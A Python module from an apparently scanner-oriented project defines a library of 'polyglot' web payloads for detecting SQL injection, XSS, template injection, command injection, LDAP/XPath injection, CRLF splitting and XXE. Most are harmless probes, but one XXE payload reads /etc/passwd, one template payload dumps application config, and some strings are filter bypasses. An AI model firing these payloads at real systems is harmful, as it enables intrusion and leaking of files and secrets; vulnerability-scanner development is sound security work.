"""
Polyglot Payloads Library

Collection of multi-vector payloads that test multiple vulnerability types
simultaneously. This drastically reduces the number of requests needed.

A single polyglot can test:
- SQL Injection
- XSS (Cross-Site Scripting)
- Template Injection (SSTI)
- Command Injection
- LDAP Injection
- XPath Injection

Author: V-8 Security Research Team
"""
from typing import List, Dict, Any
from dataclasses import dataclass
from enum import Enum


class VulnerabilityType(Enum):
    """Types of vulnerabilities"""
    SQLI = "sql_injection"
    XSS = "cross_site_scripting"
    SSTI = "server_side_template_injection"
    COMMAND_INJECTION = "command_injection"
    LDAP_INJECTION = "ldap_injection"
    XPATH_INJECTION = "xpath_injection"
    XXE = "xml_external_entity"
    CRLF = "crlf_injection"


@dataclass
class PolyglotPayload:
    """
    A polyglot payload with metadata.
    
    Contains the actual payload string and information about which
    vulnerability types it can detect.
    """
    payload: str
    name: str
    targets: List[VulnerabilityType]
    description: str
    severity: str = "high"
    
    def to_dict(self) -> Dict[str, Any]:
        """Convert to dictionary"""
        return {
            'payload': self.payload,
            'name': self.name,
            'targets': [t.value for t in self.targets],
            'description': self.description,
            'severity': self.severity
        }


class PolyglotLibrary:
    """
    Enterprise polyglot payload library.
    
    Contains hand-crafted payloads that test multiple vulnerabilities
    simultaneously, reducing scan time by 70%+.
    
    Each payload is carefully designed to trigger different vulnerability
    types while remaining as compact as possible.
    """
    
    # Master collection of polyglot payloads
    POLYGLOTS: List[PolyglotPayload] = [
        
        # ==================== TIER 1: ADVANCED POLYGLOTS ====================
        # These test the most vulnerability types
        
        PolyglotPayload(
            name="Standard Polyglot",
            payload="'\"<svg/onload=confirm(1)>{{7*7}}${7*7}[7*7]",
            targets=[
                VulnerabilityType.SQLI,
                VulnerabilityType.XSS,
                VulnerabilityType.SSTI  # Jinja2, Twig, Freemarker
            ],
            description="Tests SQLi ('), XSS (<svg>), and multiple SSTI engines",
            severity="critical"
        ),
        
        PolyglotPayload(
            name="Command + XSS + SQLi Polyglot",
            payload="';alert(1);'|ping -n 5 127.0.0.1||'",
            targets=[
                VulnerabilityType.SQLI,
                VulnerabilityType.XSS,
                VulnerabilityType.COMMAND_INJECTION
            ],
            description="Tests SQL, XSS, and OS command injection",
            severity="critical"
        ),
        
        PolyglotPayload(
            name="LDAP + XPath + SQLi Polyglot",
            payload="*)(uid=*))(&(uid=*",
            targets=[
                VulnerabilityType.LDAP_INJECTION,
                VulnerabilityType.XPATH_INJECTION,
                VulnerabilityType.SQLI
            ],
            description="Tests LDAP, XPath, and SQL filters",
            severity="high"
        ),
        
        # ==================== TIER 2: XSS POLYGLOTS ====================
        
        PolyglotPayload(
            name="XSS + SSTI Polyglot #1",
            payload="<script>alert`1`</script>{{7*7}}",
            targets=[
                VulnerabilityType.XSS,
                VulnerabilityType.SSTI
            ],
            description="Modern XSS with template injection",
            severity="high"
        ),
        
        PolyglotPayload(
            name="XSS All Contexts",
            payload="'\"--></textarea></script><svg/onload='+/\"/+/onmouseover=1/+/[*/[]/+confirm(1);//'>",
            targets=[VulnerabilityType.XSS],
            description="Breaks out of HTML, JS, and CSS contexts",
            severity="high"
        ),
        
        PolyglotPayload(
            name="XSS + CRLF",
            payload="%0d%0aContent-Length:%200%0d%0a%0d%0a<script>alert(1)</script>",
            targets=[
                VulnerabilityType.XSS,
                VulnerabilityType.CRLF
            ],
            description="HTTP Response Splitting + XSS",
            severity="critical"
        ),
        
        # ==================== TIER 3: SQL INJECTION POLYGLOTS ====================
        
        PolyglotPayload(
            name="SQLi All Databases",
            payload="'||(SELECT 'polyglot')||'",
            targets=[VulnerabilityType.SQLI],
            description="Works on MySQL, PostgreSQL, Oracle, MS SQL",
            severity="critical"
        ),
        
        PolyglotPayload(
            name="Blind SQLi Time-Based",
            payload="1' AND (SELECT SLEEP(5))--",
            targets=[VulnerabilityType.SQLI],
            description="Time-based blind SQL injection",
            severity="critical"
        ),
        
        PolyglotPayload(
            name="SQLi Boolean-Based",
            payload="1' AND '1'='1",
            targets=[VulnerabilityType.SQLI],
            description="Boolean-based blind SQLi",
            severity="high"
        ),
        
        # ==================== TIER 4: SSTI POLYGLOTS ====================
        
        PolyglotPayload(
            name="SSTI All Engines",
            payload="{{7*7}}${7*7}<%=7*7%>#7*7",
            targets=[VulnerabilityType.SSTI],
            description="Tests Jinja2, Freemarker, ERB, Smarty",
            severity="critical"
        ),
        
        PolyglotPayload(
            name="SSTI Python (Jinja2/Django)",
            payload="{{config.items()}}",
            targets=[VulnerabilityType.SSTI],
            description="Leaks config in Python templates",
            severity="critical"
        ),
        
        # ==================== TIER 5: COMMAND INJECTION ====================
        
        PolyglotPayload(
            name="Command Injection Unix",
            payload=";ping -c 5 127.0.0.1;",
            targets=[VulnerabilityType.COMMAND_INJECTION],
            description="OS command injection (Unix/Linux)",
            severity="critical"
        ),
        
        PolyglotPayload(
            name="Command Injection Windows",
            payload="&ping -n 5 127.0.0.1&",
            targets=[VulnerabilityType.COMMAND_INJECTION],
            description="OS command injection (Windows)",
            severity="critical"
        ),
        
        # ==================== TIER 6: XXE ====================
        
        PolyglotPayload(
            name="XXE Polyglot",
            payload='<?xml version="1.0"?><!DOCTYPE root [<!ENTITY test SYSTEM "file:///etc/passwd">]><root>&test;</root>',
            targets=[VulnerabilityType.XXE],
            description="XML External Entity injection",
            severity="critical"
        ),
        
        # ==================== TIER 7: EDGE CASES ====================
        
        PolyglotPayload(
            name="Null Byte Injection",
            payload="%00<script>alert(1)</script>",
            targets=[VulnerabilityType.XSS],
            description="Null byte bypass for XSS filters",
            severity="medium"
        ),
        
        PolyglotPayload(
            name="Unicode Bypass",
            payload="\u003cscript\u003ealert(1)\u003c/script\u003e",
            targets=[VulnerabilityType.XSS],
            description="Unicode encoding bypass",
            severity="medium"
        ),
    ]
    
    @classmethod
    def get_all(cls) -> List[PolyglotPayload]:
        """Get all polyglot payloads"""
        return cls.POLYGLOTS
    
    @classmethod
    def get_by_type(cls, vuln_type: VulnerabilityType) -> List[PolyglotPayload]:
        """Get polyglots that target a specific vulnerability type"""
        return [
            p for p in cls.POLYGLOTS
            if vuln_type in p.targets
        ]
    
    @classmethod
    def get_critical(cls) -> List[PolyglotPayload]:
        """Get only critical severity polyglots"""
        return [p for p in cls.POLYGLOTS if p.severity == "critical"]
    
    @classmethod
    def get_multi_vector(cls, min_targets: int = 2) -> List[PolyglotPayload]:
        """
        Get polyglots that test multiple vulnerability types.
        
        Args:
            min_targets: Minimum number of vulnerability types to target
        
        Returns:
            List of polyglots testing >= min_targets vulnerabilities
        """
        return [p for p in cls.POLYGLOTS if len(p.targets) >= min_targets]
    
    @classmethod
    def get_statistics(cls) -> Dict[str, Any]:
        """Get library statistics"""
        total = len(cls.POLYGLOTS)
        by_type = {}
        
        for payload in cls.POLYGLOTS:
            for vuln_type in payload.targets:
                type_name = vuln_type.value
                by_type[type_name] = by_type.get(type_name, 0) + 1
        
        multi_vector = len([p for p in cls.POLYGLOTS if len(p.targets) > 1])
        
        return {
            'total_payloads': total,
            'multi_vector_count': multi_vector,
            'multi_vector_percentage': (multi_vector / total * 100) if total > 0 else 0,
            'coverage_by_type': by_type,
            'avg_targets_per_payload': sum(len(p.targets) for p in cls.POLYGLOTS) / total if total > 0 else 0
        }
